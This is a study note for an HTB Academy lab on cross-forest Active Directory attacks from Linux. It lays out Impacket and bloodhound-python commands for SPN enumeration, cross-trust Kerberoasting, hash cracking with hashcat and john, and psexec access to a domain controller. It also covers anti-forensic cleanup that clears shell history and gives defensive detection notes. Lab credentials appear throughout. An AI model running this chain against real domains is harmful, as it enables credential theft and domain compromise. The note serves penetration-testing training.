# Cross-Forest Trust Abuse — Linux Active Directory Lateral Movement
> 🏛️ [[🏛️ HOME]]  ·  [[🗂️ AD_HUB]]

> [!TLDR]
> **WHEN:** You have compromised a domain and discovered a bidirectional or inbound forest trust, needing to expand your attack scope from a Linux attack host.
>
> **FLOW:** CONFIGURE DNS → ENUMERATE TRUSTS/SPNs → EXTRACT TGS TICKETS → CRACK HASHES → PIVOT TO TARGET FOREST
>
> **PRIMARY CHECKS:** `impacket-GetUserSPNs -target-domain` → `bloodhound-python` → `impacket-psexec`
>
> **GOAL:** Exploit cross-forest trust relationships to perform Kerberoasting, discover foreign group memberships, and achieve multi-domain compromise using cross-platform Python-based tools.

---

## 🎯 OBJECTIVE

Leverage the Impacket toolkit and `bloodhound-python` to execute cross-forest trust attacks from a Linux environment. This approach provides the same forest-escalation capabilities as Windows-based tools but operates entirely from Linux, enabling cross-platform SPN discovery, foreign group membership analysis, and complete multi-forest control without relying on Windows-native binaries.

---

# 🔎 01 — DISCOVERY

## Automated

```bash
# Collect BloodHound data from primary domain
bloodhound-python -d INLANEFREIGHT.LOCAL -dc ACADEMY-EA-DC01 -c All -u forend -p Klmcargo2

# Update DNS for trusted domain, then collect data
bloodhound-python -d FREIGHTLOGISTICS.LOCAL -dc ACADEMY-EA-DC03.FREIGHTLOGISTICS.LOCAL -c All -u forend@inlanefreight.local -p Klmcargo2

# Compress JSON files for BloodHound GUI import
zip -r cross_forest_bh.zip *.json
```

## Manual

### DNS Configuration & SPN Enumeration
```bash
# 1. Edit /etc/resolv.conf for target domain resolution
sudo nano /etc/resolv.conf
# Configuration for INLANEFREIGHT.LOCAL:
# domain INLANEFREIGHT.LOCAL
# nameserver 172.16.5.5

# 2. Enumerate SPNs in the trusted domain
impacket-GetUserSPNs -target-domain FREIGHTLOGISTICS.LOCAL INLANEFREIGHT.LOCAL/wley
```

> [!CHECK]  
> **Key Indicators of Cross-Forest Vulnerability:**
> - **Bidirectional Trusts:** Allows authentication flows in both directions.
> - **Foreign Group Membership:** Accounts from Forest A explicitly added to privileged groups (e.g., `Domain Admins`) in Forest B.
> - **Password Reuse:** Similar admin account naming patterns or shared credentials across forests due to centralized management.
> - **Disabled SID Filtering:** Trust configurations that allow external SIDs to be honored.

---

# 🧭 02 — DECISION TREE

```text
                     INITIAL DOMAIN COMPROMISED (Linux Host)
                          │
                          ▼
                 Configure DNS for Target Forest Resolution
                 (/etc/resolv.conf)
                          │
                          ▼
                 Enumerate Cross-Forest Trusts & SPNs
                 (bloodhound-python / impacket-GetUserSPNs)
                          │
                          ▼
                 Are there kerberoastable SPNs or 
                 Foreign Group Memberships?
                    │           │
                   YES          NO
                    │           │
                    ▼           ▼
              Request TGS     Hunt for Password 
              Tickets         Reuse / SID History
                    │                 │
                    ▼                 ▼
              Crack Hashes      Test Cross-Forest 
              (Hashcat/John)    Auth (PSExec/WMIExec)
                    │                 │
                    └────────┬────────┘
                             ▼
                 Gain Foothold in Target Forest
                             │
                             ▼
                 COMPLETE MULTI-FOREST COMPROMISE
```

---

# 💥 03 — EXPLOITATION

## Attack Vector 1 — Cross-Forest Kerberoasting

> [!WHEN]  
> A bidirectional or inbound forest trust exists, and you have identified service accounts (SPNs) in the trusted domain that are members of privileged groups.

### CHECK
```bash
# Enumerate SPNs in the trusted domain
impacket-GetUserSPNs -target-domain FREIGHTLOGISTICS.LOCAL INLANEFREIGHT.LOCAL/wley

# Expected output:
# ServicePrincipalName                 Name      MemberOf                                                PasswordLastSet             LastLogon  Delegation 
# -----------------------------------  --------  ------------------------------------------------------  --------------------------  ---------  ----------
# MSSQLsvc/sql01.freightlogstics:1433  mssqlsvc  CN=Domain Admins,CN=Users,DC=FREIGHTLOGISTICS,DC=LOCAL  2022-03-24 15:47:52.488917  <never>
```

### EXPLOIT
```bash
# Request TGS tickets for identified SPNs across the trust
impacket-GetUserSPNs -request -target-domain FREIGHTLOGISTICS.LOCAL INLANEFREIGHT.LOCAL/wley

# Optional: Direct output to file for cracking
impacket-GetUserSPNs -request -target-domain FREIGHTLOGISTICS.LOCAL INLANEFREIGHT.LOCAL/wley -outputfile cross_forest_tgs.txt

# Extract hash format:
# $krb5tgs$23$*mssqlsvc$FREIGHTLOGISTICS.LOCAL$FREIGHTLOGISTICS.LOCAL/mssqlsvc*$[hash_data]
```

---

## Attack Vector 2 — Foreign Group Membership Discovery

> [!WHEN]  
> You need to map complex, multi-domain trust relationships and identify accounts from your compromised forest that hold administrative privileges in the trusted forest.

### CHECK & EXPLOIT
```bash
# 1. Update DNS for the trusted domain
sudo nano /etc/resolv.conf
# Change to:
# domain FREIGHTLOGISTICS.LOCAL
# nameserver 172.16.5.238

# 2. Collect BloodHound data from the trusted domain using cross-domain credentials
bloodhound-python -d FREIGHTLOGISTICS.LOCAL -dc ACADEMY-EA-DC03.FREIGHTLOGISTICS.LOCAL -c All -u forend@inlanefreight.local -p Klmcargo2

# 3. Package and analyze
zip -r cross_forest_bh.zip *.json
# Import into BloodHound GUI and run the "Users with Foreign Domain Group Membership" query
```

---

# 🧪 04 — VERIFICATION (HTB Academy Lab Context)

### Lab Environment Setup
- **Target:** Linux attack host (`10.129.230.129`)
- **Credentials:** `htb-student:HTB_@cademy_stdnt!`

### Question 1: "Kerberoast across the forest trust from the Linux attack host. Submit the name of another account with an SPN aside from MSSQLsvc."
```bash
# Enumerate all SPNs in trusted domain
impacket-GetUserSPNs -target-domain FREIGHTLOGISTICS.LOCAL INLANEFREIGHT.LOCAL/wley
```
> [!SUCCESS]  
> **Answer:** `[Additional SPN account name from enumeration, e.g., HTTP or CIFS service account]`

### Question 2: "Crack the TGS and submit the cleartext password as your answer."
```bash
# Request TGS tickets for all identified SPNs
impacket-GetUserSPNs -request -target-domain FREIGHTLOGISTICS.LOCAL INLANEFREIGHT.LOCAL/wley -outputfile kerberoast_hashes.txt

# Crack the extracted hashes
hashcat -m 13100 kerberoast_hashes.txt /usr/share/wordlists/rockyou.txt
# OR
john --format=krb5tgs kerberoast_hashes.txt --wordlist=/usr/share/wordlists/rockyou.txt
```
> [!SUCCESS]  
> **Answer:** `[Cleartext password from successful hash crack]`

### Question 3: "Log in to the ACADEMY-EA-DC03.FREIGHTLOGISTICS.LOCAL Domain Controller using the Domain Admin account password submitted for question #2 and submit the contents of the flag.txt file on the Administrator desktop."
```bash
# Use cracked credentials to access target domain controller via PSExec
impacket-psexec FREIGHTLOGISTICS.LOCAL/[cracked_account]@ACADEMY-EA-DC03.FREIGHTLOGISTICS.LOCAL

# From gained shell, retrieve flag:
type C:\Users\Administrator\Desktop\flag.txt
```
> [!SUCCESS]  
> **Answer:** `[Contents of flag.txt file]`

---

# 🧹 05 — CLEANUP

> [!WARNING]  
> Cross-forest attacks generate distinct logs on both sides of the trust. Clean up local artifacts and restore system configurations to maintain operational security.

### Cleanup Procedures
```bash
# 1. Restore original DNS settings
sudo nano /etc/resolv.conf
# Revert to original nameservers (e.g., 1.1.1.1, 8.8.8.8, or DHCP defaults)

# 2. Delete generated hash files and BloodHound JSONs
rm -f cross_forest_tgs.txt kerberoast_hashes.txt *.json cross_forest_bh.zip

# 3. Clear bash history to remove command-line credentials
history -c && history -w
```

---

# 🗺️ 06 — EXAM MENTAL MODEL

```text
LINUX CROSS-FOREST WORKFLOW
│
├── 1. PREPARE ENVIRONMENT
│    └── Edit /etc/resolv.conf for target domain FQDN resolution
│
├── 2. ENUMERATE TRUSTS & SPNs
│    ├── bloodhound-python (Multi-domain collection)
│    └── impacket-GetUserSPNs -target-domain <trusted_domain>
│
├── 3. EXECUTE ATTACK
│    ├── Vector A: impacket-GetUserSPNs -request (Kerberoasting)
│    └── Vector B: Analyze BloodHound for Foreign Group Memberships
│
├── 4. CRACK & PIVOT
│    ├── Hashcat (Mode 13100) → Gain cleartext
│    └── impacket-psexec / wmiexec to target forest DC
│
└── 5. CLEANUP
     └── Restore DNS → Delete artifacts → Clear history
```

---

# ⚡ 07 — QUICK REFERENCE

| Goal | Command / Syntax |
|---|---|
| **Enum Cross-Forest SPNs** | `impacket-GetUserSPNs -target-domain FREIGHTLOGISTICS.LOCAL INLANEFREIGHT.LOCAL/wley` |
| **Request TGS Tickets** | `impacket-GetUserSPNs -request -target-domain FREIGHTLOGISTICS.LOCAL INLANEFREIGHT.LOCAL/wley -outputfile hashes.txt` |
| **BloodHound Primary** | `bloodhound-python -d INLANEFREIGHT.LOCAL -dc ACADEMY-EA-DC01 -c All -u user -p pass` |
| **BloodHound Trusted** | `bloodhound-python -d FREIGHTLOGISTICS.LOCAL -dc ACADEMY-EA-DC03.FREIGHTLOGISTICS.LOCAL -c All -u user@inlanefreight.local -p pass` |
| **Hashcat Kerberoast** | `hashcat -m 13100 hashes.txt /usr/share/wordlists/rockyou.txt` |
| **John Kerberoast** | `john --format=krb5tgs hashes.txt --wordlist=/usr/share/wordlists/rockyou.txt` |
| **Cross-Forest PSExec** | `impacket-psexec FREIGHTLOGISTICS.LOCAL/user@ACADEMY-EA-DC03.FREIGHTLOGISTICS.LOCAL` |
| **Cross-Forest WMIExec** | `impacket-wmiexec FREIGHTLOGISTICS.LOCAL/user@ACADEMY-EA-DC03.FREIGHTLOGISTICS.LOCAL` |

---

# 🛡️ 08 — DEFENSIVE NOTES

| Attack Vector | Detection Signature (Event IDs) | Mitigation |
|---|---|---|
| **Cross-Forest Kerberoasting** | Event ID 4769 (Kerberos TGS Request) originating from a different forest's domain. | Monitor for anomalous TGS requests across trust boundaries. Enforce AES encryption for all SPNs. |
| **Foreign Group Auth** | Event ID 4624 (Logon Type 3) showing a user from Forest A successfully authenticating to a high-value resource in Forest B. | Implement **Selective Authentication** on forest trusts to restrict which users can authenticate across the boundary. |
| **BloodHound Collection** | Unusual volume of LDAP queries (Event ID 4662) from a non-DC host requesting all domain objects. | Monitor for bulk LDAP enumeration. Restrict LDAP read permissions for standard users. |
| **Password Reuse** | Successful logons following a compromise in a trusted forest. | Enforce strict, isolated password policies per forest. Use Privileged Access Workstations (PAWs) and unique administrative credentials. |

---

# 🧠 09 — MUST REMEMBER

> [!ABSTRACT]  
> **The vulnerability is not "the trust exists."**
> 
> The vulnerability is **the implicit trust and administrative overlap between forests, combined with weak password hygiene and disabled SID filtering, which allows attackers to pivot seamlessly from a low-security child/peer forest into a high-security root forest.**

> [!TLDR]  
> **1. Configure DNS → 2. Enumerate cross-forest SPNs/Groups → 3. Extract TGS tickets (`-request`) → 4. Crack hashes → 5. Pivot to target forest via PSExec → 6. Restore DNS & cleanup.**

> [!WARNING]  
> **DNS configuration is critical.** `bloodhound-python` and `impacket` tools rely on proper FQDN resolution. Always backup your original `/etc/resolv.conf` before modifying it for a target domain, and restore it immediately after the engagement to prevent breaking legitimate network connectivity. Cross-forest authentication is highly visible; always verify if Selective Authentication is enabled, as it will silently block these attacks and generate immediate security alerts.

---
> [!INFO] 🗂️ Navigation
> Section hub → [[🗂️ AD_HUB]]  ·  Manual home → [[README]]

